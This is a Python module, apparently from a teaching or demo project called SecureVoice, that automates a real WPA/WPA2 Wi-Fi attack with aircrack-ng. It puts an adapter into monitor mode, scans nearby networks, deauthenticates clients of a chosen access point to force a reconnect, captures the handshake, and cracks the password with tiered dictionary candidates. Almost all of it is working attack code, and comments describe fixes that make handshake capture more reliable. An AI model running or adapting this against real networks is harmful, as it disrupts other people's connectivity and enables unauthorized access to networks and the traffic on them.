"""Real WPA/WPA2 attack module (Linux + aircrack-ng only).

Pipeline: monitor mode -> scan -> (optional) deauth -> capture handshake
-> aircrack-ng dictionary crack. Requires a monitor-mode-capable adapter.
"""
from __future__ import annotations
import csv, os, re, shutil, signal, subprocess, tempfile, threading, time
from dataclasses import dataclass


def _spawn_sudo(args: list[str], **kw) -> subprocess.Popen:
    """Popen a `sudo <tool> ...` command in its OWN process group.

    Bug fix: `sudo X` runs X as a CHILD of the sudo process. A plain
    proc.terminate()/kill() only signals that direct child -- i.e. sudo
    itself -- not X, so X (airodump-ng/aireplay-ng/aircrack-ng) was left
    running as an orphan every time a capture/scan/deauth was stopped.
    These orphans piled up on the SAME monitor interface across button
    presses, fighting each other over the channel and corrupting capture
    output -- which is why handshakes were never reliably captured even
    while actually reconnecting to the target network. start_new_session
    puts sudo (and everything it execs) in a fresh process group, so
    _kill_tree() below can tear down the whole thing at once."""
    return subprocess.Popen(args, start_new_session=True, **kw)


def _kill_tree(proc: subprocess.Popen, timeout: float = 10.0) -> None:
    try:
        os.killpg(os.getpgid(proc.pid), signal.SIGTERM)
    except (ProcessLookupError, PermissionError):
        pass
    try:
        proc.wait(timeout=timeout)
    except subprocess.TimeoutExpired:
        try:
            os.killpg(os.getpgid(proc.pid), signal.SIGKILL)
        except (ProcessLookupError, PermissionError):
            pass
        proc.wait(timeout=5)


@dataclass
class ApInfo:
    bssid: str; channel: int; essid: str; privacy: str
    clients: int = 0; power: int = -100
    def label(self):
        return f"{self.essid or '(hidden)'}  ({self.bssid}, ch {self.channel}, {self.privacy}, {self.clients} client, {self.power} dBm)"

@dataclass
class RealWifiResult:
    found: bool; password: str | None = None
    seconds: float = 0.0; detail: str = ""

def _require(tool: str):
    if shutil.which(tool) is None:
        raise RuntimeError(f"'{tool}' not found -- Kali: sudo apt install aircrack-ng")

def list_wireless_interfaces() -> list[str]:
    try:
        out = subprocess.run(["iw", "dev"], capture_output=True, text=True, timeout=10).stdout
        ifaces = re.findall(r"Interface\s+(\S+)", out)
    except Exception:
        ifaces = [n for n in os.listdir("/sys/class/net")
                  if os.path.isdir(f"/sys/class/net/{n}/wireless")]
    return [i for i in ifaces if not i.endswith("mon")]

def start_monitor(iface: str) -> str:
    _require("airmon-ng")
    subprocess.run(["sudo", "airmon-ng", "check", "kill"], capture_output=True, timeout=60)
    r = subprocess.run(["sudo", "airmon-ng", "start", iface], capture_output=True, text=True, timeout=60)
    text = (r.stdout or "") + (r.stderr or "")
    m = re.search(r"monitor mode (?:already )?enabled on (\S+)|enabling monitor mode on (\S+)", text)
    if m:
        return m.group(1) or m.group(2)
    cand = iface + "mon"
    if os.path.isdir(f"/sys/class/net/{cand}"):
        return cand
    if os.path.isdir(f"/sys/class/net/{iface}"):
        return iface
    raise RuntimeError(f"monitor mode failed on {iface}:\n{text.strip()}")

def stop_monitor(mon: str):
    subprocess.run(["sudo", "airmon-ng", "stop", mon], capture_output=True, timeout=60)

def scan_networks(mon: str, seconds: int = 12) -> list[ApInfo]:
    _require("airodump-ng")
    with tempfile.TemporaryDirectory() as tmp:
        prefix = os.path.join(tmp, "scan")
        proc = _spawn_sudo(["sudo", "airodump-ng", "-w", prefix, "--output-format", "csv", mon],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(seconds)
        _kill_tree(proc)
        aps, section = {}, None
        path = prefix + "-01.csv"
        if not os.path.exists(path):
            return []
        with open(path, newline="", errors="replace") as f:
            for row in csv.reader(f):
                if not row: continue
                h = row[0].strip().lower()
                if h.startswith("bssid"): section = "ap"; continue
                if h.startswith("station mac"): section = "cl"; continue
                if section == "ap" and len(row) >= 14:
                    bssid = row[0].strip().lower()
                    if not re.match(r"([0-9a-f]{2}:){5}[0-9a-f]{2}$", bssid): continue
                    try: power = int(row[8].strip())
                    except ValueError: power = -100
                    aps[bssid] = ApInfo(bssid, _int(row[3]), row[13].strip(), row[5].strip(), 0, power)
                elif section == "cl" and len(row) > 5:
                    b = row[0].strip().lower()
                    if re.match(r"([0-9a-f]{2}:){5}[0-9a-f]{2}$", b):
                        ap = row[5].strip().lower()
                        if ap in aps: aps[ap].clients += 1
        return sorted(aps.values(), key=lambda a: (-a.power, a.essid.lower()))

def _int(x):
    try: return int(float(x))
    except (ValueError, TypeError): return 0

def deauth_clients(mon: str, bssid: str, count: int = 5, on_event=None) -> bool:
    """The explicit 'disrupt the network' button: aireplay-ng deauth —
    knocks associated clients off so they reassociate and a fresh WPA
    handshake can be captured."""
    _require("aireplay-ng")
    if on_event: on_event(f"deauth x{count} -> {bssid} (clients will reconnect, generating handshakes)")
    proc = _spawn_sudo(["sudo", "aireplay-ng", "-0", str(count), "-a", bssid, mon],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        return proc.wait(timeout=60) == 0
    except subprocess.TimeoutExpired:
        _kill_tree(proc)
        return False

def capture_handshake(mon: str, bssid: str, channel: int, essid: str,
                      timeout: int = 180, on_event=None) -> str | None:
    """Bug fix: this used to detect success by scanning airodump-ng's
    PIPED stdout for the literal text "WPA handshake: <bssid>" -- but
    airodump-ng is a redrawing TUI tool; once its stdout isn't a real
    terminal, that text doesn't reliably show up as a plain scrolling
    line the way a naive `for line in proc.stdout` expects (it's part of
    a screen it normally redraws in place with cursor-control codes), so
    the live check essentially never fired, and this just silently rode
    out the full `timeout` every time regardless of whether a handshake
    had actually already landed. Poll the .cap FILE itself instead, via
    the same aircrack-ng check has_handshake() already uses -- a direct,
    reliable signal straight from the real capture data, independent of
    whatever airodump-ng happens to print to its stdout."""
    _require("airodump-ng")
    with tempfile.TemporaryDirectory() as tmp:
        prefix = os.path.join(tmp, "hs")
        say = (lambda m: on_event(m)) if on_event else (lambda m: None)
        say(f"capturing ch {channel} for {bssid} -- waiting for a handshake ...")
        proc = _spawn_sudo(["sudo", "airodump-ng", "-c", str(channel), "--bssid", bssid, "-w", prefix, mon],
                          stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        cap_path = prefix + "-01.cap"
        start = time.time()
        try:
            got_it = False
            last_update = 0.0
            while time.time() - start < timeout:
                if os.path.exists(cap_path) and has_handshake(cap_path, bssid):
                    say("WPA handshake captured!")
                    got_it = True
                    break
                elapsed = time.time() - start
                if elapsed - last_update >= 10:
                    last_update = elapsed
                    size = os.path.getsize(cap_path) if os.path.exists(cap_path) else 0
                    say(f"still listening ... {elapsed:.0f}s elapsed, {size} bytes captured, "
                        f"no handshake yet -- press 'Disrupt network' now if a client isn't reconnecting")
                time.sleep(2)
            if not got_it:
                say("timed out -- press 'Disrupt network (deauth)' while capturing, or try again")
        finally:
            _kill_tree(proc)
        if os.path.exists(cap_path) and has_handshake(cap_path, bssid):
            keep = os.path.join(os.path.expanduser("~"), "SecureVoice_captures")
            os.makedirs(keep, exist_ok=True)
            dest = os.path.join(keep, f"hs_{(essid or 'hidden').replace(' ', '_')}_{time.strftime('%Y%m%d_%H%M%S')}.cap")
            shutil.copy(cap_path, dest)
            return dest
        return None

def has_handshake(cap: str, bssid: str) -> bool:
    try:
        r = subprocess.run(["aircrack-ng", "-b", bssid, cap], capture_output=True, text=True, timeout=60)
        return "handshake" in (r.stdout or "").lower()
    except Exception:
        return False

# ---------------------------------------------------------------------------
# Real handshake cracking driven by the project's OWN candidate generator
# (attacks/dictionary_bruteforce.py) instead of a saved wordlist file:
# same MSA/course-first priority, same name-pair combos, same mutation
# rules -- streamed to aircrack-ng in waves, never materialized up-front.
# ---------------------------------------------------------------------------
from securevoice.attacks.dictionary_bruteforce import expand_candidates, iter_massive_candidates

TIER_PRIORITY = "priority (first 20k -- MSA, course terms, name pairs)"
TIER_FAST = "fast (full rule set, ~millions)"
TIER_EXTENDED = "extended (billions, streamed -- slow)"
WIFI_TIERS = (TIER_PRIORITY, TIER_FAST, TIER_EXTENDED)


def _priority_candidates(limit: int = 20_000):
    """The first `limit` candidates of the SAME priority-ordered stream the
    extended search uses: MSA/course terms and name-pair compounds come
    first, so a demo password built from those is found in seconds."""
    import itertools
    yield from itertools.islice(iter_massive_candidates(), limit)


def _aircrack_on_file(cap_path: str, bssid: str, list_path: str,
                      stop_event=None) -> str | None:
    """One aircrack-ng run over a candidate file. Uses -l <keyfile> (not
    stdout parsing): aircrack only writes that file when it actually finds
    the key, which is unambiguous."""
    keyfile = list_path + ".key"
    if os.path.exists(keyfile):
        os.remove(keyfile)
    proc = _spawn_sudo(
        ["sudo", "aircrack-ng", "-w", list_path, "-b", bssid, "-l", keyfile, cap_path],
        stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True, bufsize=1)
    for _line in proc.stdout:
        if stop_event is not None and stop_event.is_set():
            _kill_tree(proc)
            break
    else:
        proc.wait(timeout=30)
    if os.path.exists(keyfile):
        key = open(keyfile, encoding="utf-8", errors="replace").read().strip()
        if key:
            return key
    return None


def crack_handshake_with_generator(cap_path: str, bssid: str,
                                   tier: str = TIER_PRIORITY,
                                   on_event=None, stop_event=None,
                                   wave_size: int = 500_000) -> RealWifiResult:
    """Cracks the captured handshake using dictionary_bruteforce.py's own
    candidate logic -- no wordlist file to prepare or remember.

    TIER_PRIORITY  : first 20k priority-ordered candidates -> seconds.
    TIER_FAST      : full expand_candidates() rule set, written once to a
                     temp file (a few million lines) -> minutes on a CPU.
    TIER_EXTENDED  : iter_massive_candidates() streamed in `wave_size`
                     chunks through temp files -> hours; honest fallback.

    NOTE ON SPEED: each candidate costs aircrack-ng one PBKDF2-HMAC-SHA1
    (4096 iterations), so expect thousands/sec, NOT the millions/sec the
    in-app simulation shows for plain string comparison. That difference is
    itself a good discussion point.
    """
    _require("aircrack-ng")
    say = (lambda m: on_event(m)) if on_event else (lambda m: None)
    if not has_handshake(cap_path, bssid):
        return RealWifiResult(False, detail="no complete WPA handshake in this capture")

    start = time.perf_counter()
    tried = 0
    with tempfile.TemporaryDirectory() as tmp:
        def _run(cands_iter, label):
            nonlocal tried
            path = os.path.join(tmp, "cands.txt")
            with open(path, "w", encoding="utf-8", errors="replace") as f:
                n = 0
                for c in cands_iter:
                    f.write(c + "\n"); n += 1
            tried += n
            say(f"{label}: {n:,} candidates -> aircrack-ng ...")
            return _aircrack_on_file(cap_path, bssid, path, stop_event)

        if tier == TIER_PRIORITY or tier not in WIFI_TIERS:
            found = _run(_priority_candidates(), "priority tier")
            if found:
                return RealWifiResult(True, found, time.perf_counter() - start,
                                      f"found after ~{tried:,} candidates")
            say("priority tier missed -- switch to 'fast' tier to continue")

        elif tier == TIER_FAST:
            found = _run(iter(expand_candidates()), "fast tier (full rules)")
            if found:
                return RealWifiResult(True, found, time.perf_counter() - start,
                                      f"found after ~{tried:,} candidates")

        else:  # TIER_EXTENDED
            import itertools
            gen = iter_massive_candidates()
            while True:
                if stop_event is not None and stop_event.is_set():
                    break
                wave = list(itertools.islice(gen, wave_size))
                if not wave:
                    break
                found = _run(iter(wave), "extended tier")
                if found:
                    return RealWifiResult(True, found, time.perf_counter() - start,
                                          f"found after ~{tried:,} candidates")
                say(f"extended tier: {tried:,} candidates tried so far, continuing ...")

    return RealWifiResult(False, seconds=time.perf_counter() - start,
                          detail=f"not found in the chosen tier (~{tried:,} candidates)")
